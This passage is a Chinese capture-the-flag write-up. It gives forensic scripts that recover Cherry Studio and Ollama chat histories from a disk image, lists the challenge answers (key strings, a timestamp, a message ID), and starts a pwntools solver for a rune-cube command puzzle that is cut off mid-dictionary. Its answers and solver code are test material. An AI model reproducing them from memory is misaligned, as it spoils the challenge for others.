    lines.push(`- lastMessageAt: ${conversation.lastMessageAt || "unknown"}`);
    lines.push("");

    for (const message of conversation.messages) {
      lines.push(renderMessageMarkdown(message));
      lines.push("");
    }
  }

  return `${lines.join("\n").trim()}\n`;
}

function writeOutput(outputDir, documents) {
  fs.mkdirSync(outputDir, { recursive: true });

  fs.writeFileSync(
    path.join(outputDir, "summary.json"),
    JSON.stringify(documents.summary, null, 2),
  );
  fs.writeFileSync(
    path.join(outputDir, "live_conversations.json"),
    JSON.stringify(documents.liveConversations, null, 2),
  );
  fs.writeFileSync(
    path.join(outputDir, "recovered_conversations.json"),
    JSON.stringify(documents.recoveredConversations, null, 2),
  );
  fs.writeFileSync(
    path.join(outputDir, "live_conversations.md"),
    renderMarkdown("Cherry Studio Live Conversations", documents.liveConversations),
  );
  fs.writeFileSync(
    path.join(outputDir, "recovered_conversations.md"),
    renderMarkdown("Cherry Studio Recovered Conversations", documents.recoveredConversations),
  );
}

function main() {
  const inputPath = process.argv[2] || ".";
  const outputDir = path.resolve(process.argv[3] || "recovered_output");
  const logFiles = listLogFiles(inputPath);

  if (logFiles.length === 0) {
    throw new Error("No numeric LevelDB log files were found.");
  }

  const state = collectRecoveredState(logFiles);
  const documents = buildOutputDocuments(state);
  writeOutput(outputDir, documents);

  console.log(
    JSON.stringify(
      {
        outputDir,
        ...documents.summary,
      },
      null,
      2,
    ),
  );
}

main();
````

但是并没有发现

![image.png](./images/17.webp)

同时还看到 `cherry studio` 同目录下面还有 ollama,那很有可能是通过本地模型 ollama 命令行生成的密钥,结合 `cherry studio` 前面的对话记录能看出对安全性要求比较高那可能是这样,ollama 需要解析 `abc\Users\Administrator\AppData\Local\Ollama\db.sqlite` 数据库

`````python
from __future__ import annotations

import argparse
import json
import re
import sqlite3
from datetime import datetime
from pathlib import Path
from typing import Any

APP_LOG_PATTERN = re.compile(
    r"time=(?P<time>\S+)\s+.*?http.method=(?P<method>\S+)\s+http.path=(?P<path>\S+)\s+.*?"
    r"http.status=(?P<status>\d+)\s+http.d=(?P<duration>\S+)\s+request_id=(?P<request_id>\d+)"
)

SERVER_LOG_PATTERN = re.compile(
    r'^\[GIN\]\s+(?P<time>\d{4}/\d{2}/\d{2}\s+-\s+\d{2}:\d{2}:\d{2})\s+\|\s+'
    r'(?P<status>\d+)\s+\|\s+(?P<duration>[^|]+)\|\s+(?P<client>[^|]+)\|\s+'
    r'(?P<method>\S+)\s+"(?P<path>[^"]+)"'
)

def file_metadata(path: Path) -> dict[str, Any]:
    if not path.exists():
        return {
            "path": str(path),
            "exists": False,
        }

    stat = path.stat()
    return {
        "path": str(path),
        "exists": True,
        "size": stat.st_size,
        "modified_at": stat.st_mtime,
        "modified_at_iso": datetime.fromtimestamp(stat.st_mtime).astimezone().isoformat(),
    }

def parse_app_log(path: Path) -> list[dict[str, Any]]:
    events: list[dict[str, Any]] = []
    if not path.exists():
        return events

    text = path.read_text(encoding="utf-8", errors="replace")
    for lineno, line in enumerate(text.splitlines(), start=1):
        match = APP_LOG_PATTERN.search(line)
        if not match:
            continue

        path_value = match.group("path")
        if "/api/v1/chat" not in path_value and "/api/v1/chats" not in path_value:
            continue

        chat_id = None
        chat_match = re.search(r"/api/v1/chat/([^/\s]+)", path_value)
        if chat_match:
            candidate = chat_match.group(1)
            if candidate not in {"{id}", "new"}:
                chat_id = candidate

        events.append(
            {
                "source": "app.log",
                "line": lineno,
                "time": match.group("time"),
                "method": match.group("method"),
                "path": path_value,
                "status": int(match.group("status")),
                "duration": match.group("duration"),
                "request_id": match.group("request_id"),
                "chat_id": chat_id,
                "raw": line,
            }
        )

    return events

def parse_server_log(path: Path) -> list[dict[str, Any]]:
    events: list[dict[str, Any]] = []
    if not path.exists():
        return events

    text = path.read_text(encoding="utf-8", errors="replace")
    for lineno, line in enumerate(text.splitlines(), start=1):
        match = SERVER_LOG_PATTERN.search(line)
        if not match:
            continue

        path_value = match.group("path")
        if path_value not in {"/api/chat", "/api/show", "/api/tags", "/api/version"}:
            continue

        events.append(
            {
                "source": "server.log",
                "line": lineno,
                "time": match.group("time"),
                "method": match.group("method"),
                "path": path_value,
                "status": int(match.group("status")),
                "duration": match.group("duration").strip(),
                "client": match.group("client").strip(),
                "raw": line,
            }
        )

    return events

def clean_title(title: str) -> str:
    title = (title or "").strip()
    if title:
        return title
    return "Untitled"

def infer_title(messages: list[dict[str, Any]]) -> str:
    for message in messages:
        if message["role"] == "user":
            first_line = (message["content"] or "").strip().splitlines()[0:1]
            if first_line:
                line = first_line[0].strip()
                if line:
                    return line[:80]
    return "Untitled"

def safe_name(value: str) -> str:
    value = re.sub(r"[<>:\"/\\\\|?*]", "_", value).strip()
    value = value.replace(" ", "_")
    return value[:80] or "untitled"

def fenced_block(text: str) -> str:
    if not text:
        return "_empty_"
    return f"````text\n{text}\n````"

def load_database(db_path: Path) -> dict[str, Any]:
    conn = sqlite3.connect(f"file:{db_path.as_posix()}?mode=ro", uri=True)
    conn.row_factory = sqlite3.Row
    cur = conn.cursor()

    attachments_by_message: dict[int, list[dict[str, Any]]] = {}
    for row in cur.execute(
        "select id, message_id, filename, length(data) as data_size from attachments order by id"
    ):
        attachments_by_message.setdefault(row["message_id"], []).append(
            {
                "id": row["id"],
                "filename": row["filename"],
                "data_size": row["data_size"],
            }
        )

    tool_calls_by_message: dict[int, list[dict[str, Any]]] = {}
    for row in cur.execute(
        """
        select id, message_id, type, function_name, function_arguments, function_result
        from tool_calls
        order by id
        """
    ):
        tool_calls_by_message.setdefault(row["message_id"], []).append(
            {
                "id": row["id"],
                "type": row["type"],
                "function_name": row["function_name"],
                "function_arguments": row["function_arguments"],
                "function_result": row["function_result"],
            }
        )

    chats: list[dict[str, Any]] = []
    chat_rows = cur.execute("select id, title, created_at, browser_state from chats order by created_at").fetchall()

    for chat_row in chat_rows:
        messages: list[dict[str, Any]] = []
        model_names: set[str] = set()

        message_rows = cur.execute(
            """
            select
                id, chat_id, role, content, thinking, stream, model_name, created_at, updated_at,
                thinking_time_start, thinking_time_end, tool_result
            from messages
            where chat_id = ?
            order by created_at, id
            """,
            (chat_row["id"],),
        ).fetchall()

        for message_row in message_rows:
            model_name = message_row["model_name"]
            if model_name:
                model_names.add(model_name)

            messages.append(
                {
                    "id": message_row["id"],
                    "chat_id": message_row["chat_id"],
                    "role": message_row["role"],
                    "created_at": message_row["created_at"],
                    "updated_at": message_row["updated_at"],
                    "stream": bool(message_row["stream"]),
                    "model_name": model_name,
                    "thinking_time_start": message_row["thinking_time_start"],
                    "thinking_time_end": message_row["thinking_time_end"],
                    "content": message_row["content"],
                    "content_length": len(message_row["content"] or ""),
                    "thinking": message_row["thinking"],
                    "thinking_length": len(message_row["thinking"] or ""),
                    "tool_result": message_row["tool_result"],
                    "tool_result_length": len(message_row["tool_result"] or ""),
                    "attachments": attachments_by_message.get(message_row["id"], []),
                    "tool_calls": tool_calls_by_message.get(message_row["id"], []),
                }
            )

        chats.append(
            {
                "chat_id": chat_row["id"],
                "title": chat_row["title"],
                "clean_title": clean_title(chat_row["title"]),
                "inferred_title": infer_title(messages),
                "created_at": chat_row["created_at"],
                "browser_state": chat_row["browser_state"],
                "message_count": len(messages),
                "models": sorted(model_names),
                "messages": messages,
            }
        )

    summary = {
        "chat_count": cur.execute("select count(*) from chats").fetchone()[0],
        "message_count": cur.execute("select count(*) from messages").fetchone()[0],
        "attachment_count": cur.execute("select count(*) from attachments").fetchone()[0],
        "tool_call_count": cur.execute("select count(*) from tool_calls").fetchone()[0],
        "thinking_nonempty_count": cur.execute(
            "select count(*) from messages where coalesce(thinking, '') <> ''"
        ).fetchone()[0],
        "tool_result_nonempty_count": cur.execute(
            "select count(*) from messages where coalesce(tool_result, '') <> ''"
        ).fetchone()[0],
    }

    conn.close()
    return {
        "summary": summary,
        "chats": chats,
    }

def build_report(base_dir: Path) -> dict[str, Any]:
    db_path = base_dir / "Users" / "Administrator" / "AppData" / "Local" / "Ollama" / "db.sqlite"
    app_log_path = base_dir / "Users" / "Administrator" / "AppData" / "Local" / "Ollama" / "app.log"
    server_log_path = base_dir / "Users" / "Administrator" / "AppData" / "Local" / "Ollama" / "server.log"
    wal_path = base_dir / "Users" / "Administrator" / "AppData" / "Local" / "Ollama" / "db.sqlite-wal"

    data = load_database(db_path)
    app_events = parse_app_log(app_log_path)
    server_events = parse_server_log(server_log_path)

    chat_event_map: dict[str, list[dict[str, Any]]] = {}
    for event in app_events:
        chat_id = event.get("chat_id")
        if chat_id:
            chat_event_map.setdefault(chat_id, []).append(event)

    for chat in data["chats"]:
        chat["app_log_events"] = chat_event_map.get(chat["chat_id"], [])

    return {
        "base_dir": str(base_dir),
        "evidence_files": {
            "db": file_metadata(db_path),
            "wal": file_metadata(wal_path),
            "app_log": file_metadata(app_log_path),
            "server_log": file_metadata(server_log_path),
        },
        "summary": data["summary"],
        "global_app_events": app_events,
        "global_server_events": server_events,
        "chats": data["chats"],
    }

def render_markdown(report: dict[str, Any]) -> str:
    lines: list[str] = []
    lines.append("# Ollama 对话恢复报告")
    lines.append("")
    lines.append("## 证据文件")
    lines.append("")
    for key, meta in report["evidence_files"].items():
        lines.append(f"- {key}: `{meta['path']}`")
        lines.append(f"  - exists: `{meta['exists']}`")
        if meta["exists"]:
            lines.append(f"  - size: `{meta['size']}`")
            lines.append(f"  - modified_at_epoch: `{meta['modified_at']}`")
    lines.append("")
    lines.append("## 总览")
    lines.append("")
    summary = report["summary"]
    for key, value in summary.items():
        lines.append(f"- {key}: `{value}`")
    lines.append("")
    lines.append(f"- global_app_event_count: `{len(report['global_app_events'])}`")
    lines.append(f"- global_server_event_count: `{len(report['global_server_events'])}`")
    lines.append("")
    lines.append("## Chat 列表")
    lines.append("")
    for index, chat in enumerate(report["chats"], start=1):
        title = chat["clean_title"] if chat["title"] else chat["inferred_title"]
        lines.append(
            f"- Chat {index}: `{chat['chat_id']}` | title=`{title}` | created_at=`{chat['created_at']}` | "
            f"message_count=`{chat['message_count']}` | models=`{', '.join(chat['models']) or 'N/A'}`"
        )
    lines.append("")

    lines.append("## Global Server Timeline")
    lines.append("")
    for event in report["global_server_events"]:
        lines.append(
            f"- line `{event['line']}` | time=`{event['time']}` | method=`{event['method']}` | "
            f"path=`{event['path']}` | status=`{event['status']}` | duration=`{event['duration']}`"
        )
    lines.append("")

    for index, chat in enumerate(report["chats"], start=1):
        title = chat["clean_title"] if chat["title"] else chat["inferred_title"]
        lines.append(f"## Chat {index}: {title}")
        lines.append("")
        lines.append(f"- chat_id: `{chat['chat_id']}`")
        lines.append(f"- stored_title: `{chat['title'] or ''}`")
        lines.append(f"- inferred_title: `{chat['inferred_title']}`")
        lines.append(f"- created_at: `{chat['created_at']}`")
        lines.append(f"- message_count: `{chat['message_count']}`")
        lines.append(f"- models: `{', '.join(chat['models']) or 'N/A'}`")
        lines.append(f"- app_log_event_count: `{len(chat['app_log_events'])}`")
        lines.append("")

        if chat["app_log_events"]:
            lines.append("### App Log Timeline")
            lines.append("")
            for event in chat["app_log_events"]:
                lines.append(
                    f"- line `{event['line']}` | time=`{event['time']}` | method=`{event['method']}` | "
                    f"path=`{event['path']}` | status=`{event['status']}` | duration=`{event['duration']}`"
                )
            lines.append("")

        lines.append("### Messages")
        lines.append("")
        for message in chat["messages"]:
            lines.append(f"#### Message {message['id']}")
            lines.append("")
            lines.append(f"- role: `{message['role']}`")
            lines.append(f"- created_at: `{message['created_at']}`")
            lines.append(f"- updated_at: `{message['updated_at']}`")
            lines.append(f"- model_name: `{message['model_name'] or ''}`")
            lines.append(f"- stream: `{message['stream']}`")
            lines.append(f"- content_length: `{message['content_length']}`")
            lines.append(f"- thinking_length: `{message['thinking_length']}`")
            lines.append(f"- tool_result_length: `{message['tool_result_length']}`")
            lines.append(f"- thinking_time_start: `{message['thinking_time_start'] or ''}`")
            lines.append(f"- thinking_time_end: `{message['thinking_time_end'] or ''}`")
            lines.append(f"- attachment_count: `{len(message['attachments'])}`")
            lines.append(f"- tool_call_count: `{len(message['tool_calls'])}`")
            lines.append("")
            lines.append("Content:")
            lines.append(fenced_block(message["content"]))
            lines.append("")
            lines.append("Thinking:")
            lines.append(fenced_block(message["thinking"]))
            lines.append("")
            lines.append("Tool Result:")
            lines.append(fenced_block(message["tool_result"]))
            lines.append("")

            if message["attachments"]:
                lines.append("Attachments:")
                for attachment in message["attachments"]:
                    lines.append(
                        f"- id=`{attachment['id']}` | filename=`{attachment['filename']}` | "
                        f"data_size=`{attachment['data_size']}`"
                    )
                lines.append("")

            if message["tool_calls"]:
                lines.append("Tool Calls:")
                for tool_call in message["tool_calls"]:
                    lines.append(
                        f"- id=`{tool_call['id']}` | type=`{tool_call['type']}` | "
                        f"function_name=`{tool_call['function_name']}`"
                    )
                    lines.append("Arguments:")
                    lines.append(fenced_block(tool_call["function_arguments"]))
                    lines.append("")
                    lines.append("Result:")
                    lines.append(fenced_block(tool_call["function_result"]))
                    lines.append("")

    return "\n".join(lines).rstrip() + "\n"

def write_outputs(report: dict[str, Any], output_dir: Path) -> None:
    output_dir.mkdir(parents=True, exist_ok=True)
    chats_dir = output_dir / "per_chat"
    chats_dir.mkdir(parents=True, exist_ok=True)

    (output_dir / "ollama_chats_detailed.json").write_text(
        json.dumps(report, ensure_ascii=False, indent=2),
        encoding="utf-8-sig",
    )
    (output_dir / "ollama_chats_detailed.md").write_text(
        render_markdown(report),
        encoding="utf-8-sig",
    )

    for index, chat in enumerate(report["chats"], start=1):
        title = chat["clean_title"] if chat["title"] else chat["inferred_title"]
        filename = f"{index:02d}_{safe_name(title)}_{chat['chat_id']}.md"
        chat_only_report = {
            "summary": report["summary"],
            "evidence_files": report["evidence_files"],
            "global_app_events": [],
            "global_server_events": [],
            "chats": [chat],
        }
        (chats_dir / filename).write_text(
            render_markdown(chat_only_report),
            encoding="utf-8-sig",
        )

def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(description="Export Ollama chat history from a recovered Windows directory.")
    parser.add_argument(
        "--base-dir",
        default=".",
        help="Workspace root containing the recovered Windows directory tree.",
    )
    parser.add_argument(
        "--output-dir",
        default="recovery_reports/ollama",
        help="Directory where the exported report files will be written.",
    )
    return parser.parse_args()

def main() -> None:
    args = parse_args()
    base_dir = Path(args.base_dir).resolve()
    output_dir = Path(args.output_dir).resolve()
    report = build_report(base_dir)
    write_outputs(report, output_dir)
    print(f"Wrote detailed Ollama report to: {output_dir}")

if __name__ == "__main__":
    main()
`````

![image.png](./images/18.webp)

![image.png](./images/19.webp)

![image.png](./images/20.webp)

![image.png](./images/21.webp)

得到第二密钥

```
4dE23eFgH7kLmNpOqRstUvWxYz012345678901234567890123456789
```

同时根据第二密钥的生成时间转时间戳得到第三密钥

```
1772720724
```

```
5.最终可以使用的完整密钥的内容
zQt$d3! GIS9l.aR@7ELNA9 ! fK2@pL4 #tM6 $wN8%yR1^uD3&hJ5*Z17727207244dE23eFgH7kLmNpOqRstUvWxYz012345678901234567890123456789
```

根据最开始恢复出来的记事本信息得到密钥的拼接顺序是 1-4-3-2,问了出题人中间没有-连接

```
6.ollama 客户端 no such host 的时间(时间格式 YYYY/MM/DDTHH:MM:SS)。
2026/03/05T21:58:17
```

直接爆搜

![image.png](./images/22.webp)

```
7.为了让本地模型输出固定格式的密钥,嫌疑人最后在某一会话中得到了这个 prompt,请提供得到这个 prompt 的 messageid
40854344-3f6e-4464-a07f-b39d42f5adc5
```

其实还是之前 cherry 里面的对话记录

![image.png](./images/23.webp)

七个答案拼起来

![image.png](./images/24.webp)

### SU_Artifact_Online

此题详细的 WP 可以看出题人的博客,先对 `something mysterious.txt` 做替换分析可以发现它对应的是 `Robert A. Heinlein` 的 `All You Zombies` 片段,那我们能拿到一套比较完整的 plain 到 rune 的映射

```
a -> ᚠ   b -> ᚢ   c -> ᚦ   d -> ᚨ   e -> ᚱ   f -> ᚲ
g -> ᚷ   h -> ᚹ   i -> ᚺ   k -> ᛁ   l -> ᛃ   m -> ᛇ
n -> ᛈ   o -> ᛉ   p -> ᛋ   r -> ᛒ   s -> ᛖ   t -> ᛗ
u -> ᛚ   v -> ᛜ   w -> ᛟ   x -> ᛞ   y -> ᛣ
space -> ᛨ   . -> ᛧ   , -> ᛥ   ; -> ᛦ
```

连上靶机解完 PoW 之后可以看到一个 5x5 的 cube 面板,这里有两种模式包括 Twist 模式(通过 `R/C/F` 系列操作转动 5x5 cube)和 Activate 模式(在某一面上按“横竖交替取点”的规则选字符,最后组成一条命令执行),所以这题需要自动提取六个面然后本地模拟所有 twist 并搜索目标字符串能否在某个面上被合法取出,然后放回操作链执行,然后有个 hint

```
hint: Try to craft some commands to find the secret outside the current directory.
```

就说明需要去找别的目录,这里最后的脚本里面短命令继续 BFS 而长命令走自适应 beam search

```python
#!/usr/bin/env python3
import argparse
import hashlib
import re
import sys
import time
from collections import Counter
from collections import deque
from itertools import count
from operator import itemgetter
from typing import Dict, Iterable, List, Optional, Sequence, Tuple

from pwn import context, remote

HOST = "pwn-d1533b91d4.adworld.xctf.org.cn"
PORT = 9999
SIZE = 5
RUNE_RE = re.compile(r"[\u16A0-\u16FF]")

Y_MOVES = ["R1", "R2", "R3", "R4", "R5"]
YI_MOVES = ["R5'", "R4'", "R3'", "R2'", "R1'"]
X_MOVES = ["C1", "C2", "C3", "C4", "C5"]
XI_MOVES = ["C5'", "C4'", "C3'", "C2'", "C1'"]

FACE_TO_FRONT = {
    "F": [],
    "R": Y_MOVES[:],
    "B": Y_MOVES[:] + Y_MOVES[:],
    "L": Y_MOVES[:] + Y_MOVES[:] + Y_MOVES[:],
    "D": X_MOVES[:],
    "U": XI_MOVES[:],
}

# Candidate rune-words derived from All You Zombies themes.
CANDIDATE_RUNES: Dict[str, List[str]] = {
    "all": ["ᚨᛚᛚ", "ᚨᛚᚲ"],
    "you": ["ᛦᛟᚢ", "ᛧᛟᚢ", "ᛨᛟᚢ", "ᛃᛟᚢ"],
    "boy": ["ᛒᛟᛃ", "ᛒᛟᛦ", "ᛒᛟᛧ", "ᛒᛟᛨ"],
    "byron": ["ᛒᛦᚱᛟᚾ", "ᛒᛧᚱᛟᚾ", "ᛒᛨᚱᛟᚾ", "ᛒᛃᚱᛟᚾ"],
    "bomb": ["ᛒᛟᛗᛒ"],
    "bomber": ["ᛒᛟᛗᛒᛖᚱ"],
    "bar": ["ᛒᚨᚱ"],
    "bartender": ["ᛒᚨᚱᛏᛖᚾᛞᛖᚱ"],
    "baby": ["ᛒᚨᛒᛦ", "ᛒᚨᛒᛧ", "ᛒᚨᛒᛨ", "ᛒᚨᛒᛃ"],
    "birth": ["ᛒᛁᚱᚦ"],
    "bottle": ["ᛒᛟᛏᛏᛚᛖ"],
    "child": ["ᚲᚺᛁᛚᛞ", "ᛤᚺᛁᛚᛞ"],
    "circle": ["ᚲᛁᚱᚲᛚᛖ", "ᛤᛁᚱᛤᛚᛖ", "ᚲᛁᚱᛤᛚᛖ", "ᛤᛁᚱᚲᛚᛖ"],
    "causal": ["ᚲᚨᚢᛋᚨᛚ", "ᛤᚨᚢᛋᚨᛚ"],
    "cycle": ["ᚲᛦᚲᛚᛖ", "ᚲᛧᚲᛚᛖ", "ᚲᛨᚲᛚᛖ", "ᚲᛃᚲᛚᛖ"],
    "daughter": ["ᛞᚨᚢᚷᚺᛏᛖᚱ"],
    "self": ["ᛋᛖᛚᚠ"],
    "jane": ["ᛃᚨᚾᛖ"],
    "janey": ["ᛃᚨᚾᛖᛃ", "ᛃᚨᚾᛖᛦ", "ᛃᚨᚾᛖᛧ", "ᛃᚨᚾᛖᛨ"],
    "ring": ["ᚱᛁᛜ"],
    "snake": ["ᛋᚾᚨᚲᛖ", "ᛋᚾᚨᛤᛖ"],
    "nasty": ["ᚾᚨᛋᛏᛃ", "ᚾᚨᛋᛏᛦ", "ᚾᚨᛋᛏᛧ", "ᚾᚨᛋᛏᛨ"],
    "needless_risks": ["ᚾᛖᛖᛞᛚᛖᛋᛋᛨᚱᛁᛋᚲᛋ", "ᚾᛖᛖᛞᛚᛖᛋᛋᛨᚱᛁᛋᛤᛋ"],
    "touchy": ["ᛏᛟᚢᚲᚺᛃ", "ᛏᛟᚢᚲᚺᛦ", "ᛏᛟᚢᚲᚺᛧ", "ᛏᛟᚢᚲᚺᛨ"],
    "touchy_temper": [
        "ᛏᛟᚢᚲᚺᛃᛨᛏᛖᛗᛈᛖᚱ",
        "ᛏᛟᚢᚲᚺᛦᛨᛏᛖᛗᛈᛖᚱ",
        "ᛏᛟᚢᚲᚺᛧᛨᛏᛖᛗᛈᛖᚱ",
        "ᛏᛟᚢᚲᚺᛨᛨᛏᛖᛗᛈᛖᚱ",
    ],
    "racket": ["ᚱᚨᚲᚲᛖᛏ", "ᚱᚨᛤᛤᛖᛏ", "ᚱᚨᚲᛤᛖᛏ", "ᚱᚨᛤᚲᛖᛏ"],
    "double_shot": ["ᛞᛟᚢᛒᛚᛖᛨᛋᚺᛟᛏ"],
    "recruit": ["ᚱᛖᚲᚱᚢᛁᛏ", "ᚱᛖᛤᚱᚢᛁᛏ"],
    "sap": ["ᛋᚨᛈ"],
    "swish": ["ᛋᚹᛁᛋᚺ", "ᛉᚹᛁᛋᚺ", "ᛋᚹᛁᛉᚺ", "ᛉᚹᛁᛉᚺ"],
    "critical": ["ᚲᚱᛁᛏᛁᚲᚨᛚ", "ᛤᚱᛁᛏᛁᛤᚨᛚ", "ᚲᚱᛁᛏᛁᛤᚨᛚ", "ᛤᚱᛁᛏᛁᚲᚨᛚ"],
    "tail": ["ᛏᚨᛁᛚ"],
    "own_tail": ["ᛟᚹᚾᛨᛏᚨᛁᛚ"],
    "its_own_tail": ["ᛁᛏᛋᛨᛟᚹᚾᛨᛏᚨᛁᛚ"],
    "eats_its_own_tail": ["ᛖᚨᛏᛋᛨᛁᛏᛋᛨᛟᚹᚾᛨᛏᚨᛁᛚ"],
    "temporal": ["ᛏᛖᛗᛈᛟᚱᚨᛚ"],
    "manipulation": ["ᛗᚨᚾᛁᛈᚢᛚᚨᛏᛁᛟᚾ"],
    "temporal_manipulation": ["ᛏᛖᛗᛈᛟᚱᚨᛚᛨᛗᚨᚾᛁᛈᚢᛚᚨᛏᛁᛟᚾ"],
    "temporal_bureau": ["ᛏᛖᛗᛈᛟᚱᚨᛚᛨᛒᚢᚱᛖᚨᚢ"],
    "ever": ["ᛖᚢᛖᚱ"],
    "and_ever": ["ᚨᚾᛞᛨᛖᚢᛖᚱ"],
    "forever": ["ᚠᛟᚱᛖᚢᛖᚱ"],
    "forever_and_ever": ["ᚠᛟᚱᛖᚢᛖᚱᛨᚨᚾᛞᛨᛖᚢᛖᚱ"],
    "snake_that_eats_its_own_tail": [
        "ᛋᚾᚨᚲᛖᛨᚦᚨᛏᛨᛖᚨᛏᛋᛨᛁᛏᛋᛨᛟᚹᚾᛨᛏᚨᛁᛚ",
        "ᛋᚾᚨᛤᛖᛨᚦᚨᛏᛨᛖᚨᛏᛋᛨᛁᛏᛋᛨᛟᚹᚾᛨᛏᚨᛁᛚ",
    ],
    "the_snake_that_eats_its_own_tail": [
        "ᚦᛖᛨᛋᚾᚨᚲᛖᛨᚦᚨᛏᛨᛖᚨᛏᛋᛨᛁᛏᛋᛨᛟᚹᚾᛨᛏᚨᛁᛚ",
        "ᚦᛖᛨᛋᚾᚨᛤᛖᛨᚦᚨᛏᛨᛖᚨᛏᛋᛨᛁᛏᛋᛨᛟᚹᚾᛨᛏᚨᛁᛚ",
    ],
    "all_you_zombies": [
        "ᚨᛚᛚᛨᛦᛟᚢᛨᛋᛟᛗᛒᛁᛖᛋ",
        "ᚨᛚᛚᛨᛧᛟᚢᛨᛋᛟᛗᛒᛁᛖᛋ",
        "ᚨᛚᛚᛨᛨᛟᚢᛨᛋᛟᛗᛒᛁᛖᛋ",
        "ᚨᛚᛚᛨᛃᛟᚢᛨᛋᛟᛗᛒᛁᛖᛋ",
    ],
    "allyouzombies": [
        "ᚨᛚᛚᛦᛟᚢᛉᛟᛗᛒᛁᛖᛋ",
        "ᚨᛚᛚᛧᛟᚢᛉᛟᛗᛒᛁᛖᛋ",
        "ᚨᛚᛚᛨᛟᚢᛉᛟᛗᛒᛁᛖᛋ",
        "ᚨᛚᛚᛃᛟᚢᛉᛟᛗᛒᛁᛖᛋ",
        "ᚨᛚᛚᛦᛟᚢᛋᛟᛗᛒᛁᛖᛋ",
        "ᚨᛚᛚᛧᛟᚢᛋᛟᛗᛒᛁᛖᛋ",
        "ᚨᛚᛚᛨᛟᚢᛋᛟᛗᛒᛁᛖᛋ",
        "ᚨᛚᛚᛃᛟᚢᛋᛟᛗᛒᛁᛖᛋ",
    ],
    "my_own_grandpa": [
        "ᛗᛦᛨᛟᚹᚾᛨᚷᚱᚨᚾᛞᛈᚨ",
        "ᛗᛧᛨᛟᚹᚾᛨᚷᚱᚨᚾᛞᛈᚨ",
        "ᛗᛨᛨᛟᚹᚾᛨᚷᚱᚨᚾᛞᛈᚨ",
        "ᛗᛃᛨᛟᚹᚾᛨᚷᚱᚨᚾᛞᛈᚨ",
    ],
    "own_grandpa": ["ᛟᚹᚾᛨᚷᚱᚨᚾᛞᛈᚨ"],
    "zombie": ["ᛋᛟᛗᛒᛁᛖ"],
    "zombies": ["ᛋᛟᛗᛒᛁᛖᛋ"],
    "unmarried_mother": ["ᚢᚾᛗᚨᚱᚱᛁᛖᛞᛨᛗᛟᚦᛖᚱ"],
    "time": ["ᛏᛁᛗᛖ"],
    "mother": ["ᛗᛟᚦᛖᚱ"],
    "parent": ["ᛈᚨᚱᛖᚾᛏ"],
    "pops": ["ᛈᛟᛈᛋ", "ᛈᛟᛈᛉ"],
    "father": ["ᚠᚨᚦᛖᚱ"],
    "fate": ["ᚠᚨᛏᛖ"],
    "fizzle": ["ᚠᛁᛋᛋᛚᛖ"],
    "fizzle_bomber": ["ᚠᛁᛋᛋᛚᛖᛨᛒᛟᛗᛒᛖᚱ"],
    "heinlein": ["ᚺᛖᛁᚾᛚᛖᛁᚾ"],
    "know": ["ᚲᚾᛟᚹ", "ᛤᚾᛟᚹ"],
    "grandpa": ["ᚷᚱᚨᚾᛞᛈᚨ"],
    "janus": ["ᛃᚨᚾᚢᛋ"],
    "loop": ["ᛚᛟᛟᛈ"],
    "paradox": ["ᛈᚨᚱᚨᛞᛟᚲ", "ᛈᚨᚱᚨᛞᛟᛤ"],
    "machine": ["ᛗᚨᚲᚺᛁᚾᛖ", "ᛗᚨᛤᚺᛁᚾᛖ"],
    "wyrd": ["ᚹᛦᚱᛞ", "ᚹᛧᚱᛞ", "ᚹᛨᚱᛞ", "ᚹᛃᚱᛞ"],
    "war": ["ᚹᚨᚱ"],
    "history": ["ᚺᛁᛋᛏᛟᚱᛃ", "ᚺᛁᛋᛏᛟᚱᛦ", "ᚺᛁᛋᛏᛟᚱᛧ", "ᚺᛁᛋᛏᛟᚱᛨ"],
    "orphanage": ["ᛟᚱᛈᚺᚨᚾᚨᚷᛖ"],
    "scar": ["ᛋᚲᚨᚱ", "ᛋᛤᚨᚱ"],
    "space": ["ᛋᛈᚨᚲᛖ", "ᛋᛈᚨᛤᛖ"],
    "spell": ["ᛋᛈᛖᛚᛚ"],
    "rune": ["ᚱᚢᚾᛖ"],
    "runes": ["ᚱᚢᚾᛖᛋ", "ᚱᚢᚾᛖᛉ"],
    "twist": ["ᛏᚹᛁᛋᛏ"],
    "activate": ["ᚨᚲᛏᛁᚢᚨᛏᛖ", "ᚨᛤᛏᛁᚢᚨᛏᛖ"],
    "verify": ["ᚢᛖᚱᛁᚠᛦ", "ᚢᛖᚱᛁᚠᛧ", "ᚢᛖᚱᛁᚠᛨ", "ᚢᛖᚱᛁᚠᛃ"],
    "corps": ["ᚲᛟᚱᛈᛋ", "ᛤᛟᚱᛈᛋ"],
    "clinic": ["ᚲᛚᛁᚾᛁᚲ", "ᛤᛚᛁᚾᛁᛤ", "ᚲᛚᛁᚾᛁᛤ", "ᛤᛚᛁᚾᛁᚲ"],
    "orphan": ["ᛟᚱᛈᚺᚨᚾ"],
    "agent": ["ᚨᚷᛖᚾᛏ"],
    "artifact": ["ᚨᚱᛏᛁᚠᚨᚲᛏ", "ᚨᚱᛏᛁᚠᚨᛤᛏ"],
    "bureau": ["ᛒᚢᚱᛖᚨᚢ"],
    "bootstrap": ["ᛒᛟᛟᛏᛋᛏᚱᚨᛈ"],
    "barkeep": ["ᛒᚨᚱᚲᛖᛖᛈ", "ᛒᚨᚱᛤᛖᛖᛈ"],
    "came": ["ᚲᚨᛗᛖ", "ᛤᚨᛗᛖ"],
    "came_from": ["ᚲᚨᛗᛖᛨᚠᚱᛟᛗ", "ᛤᚨᛗᛖᛨᚠᚱᛟᛗ"],
    "word": ["ᚹᛟᚱᛞ"],
    "confession": ["ᚲᛟᚾᚠᛖᛋᛋᛁᛟᚾ", "ᛤᛟᚾᚠᛖᛋᛋᛁᛟᚾ"],
    "confession_stories": ["ᚲᛟᚾᚠᛖᛋᛋᛁᛟᚾᛨᛋᛏᛟᚱᛁᛖᛋ", "ᛤᛟᚾᚠᛖᛋᛋᛁᛟᚾᛨᛋᛏᛟᚱᛁᛖᛋ"],
    "four_cents_a_word": ["ᚠᛟᚢᚱᛨᚲᛖᚾᛏᛋᛨᚨᛨᚹᛟᚱᛞ", "ᚠᛟᚢᚱᛨᛤᛖᚾᛏᛋᛨᚨᛨᚹᛟᚱᛞ"],
    "old_underwear": ["ᛟᛚᛞᛨᚢᚾᛞᛖᚱᚹᛖᚨᚱ"],
    "secret": ["ᛋᛖᚲᚱᛖᛏ", "ᛋᛖᛤᚱᛖᛏ"],
    "stories": ["ᛋᛏᛟᚱᛁᛖᛋ"],
    "truth": ["ᛏᚱᚢᛏᚺ"],
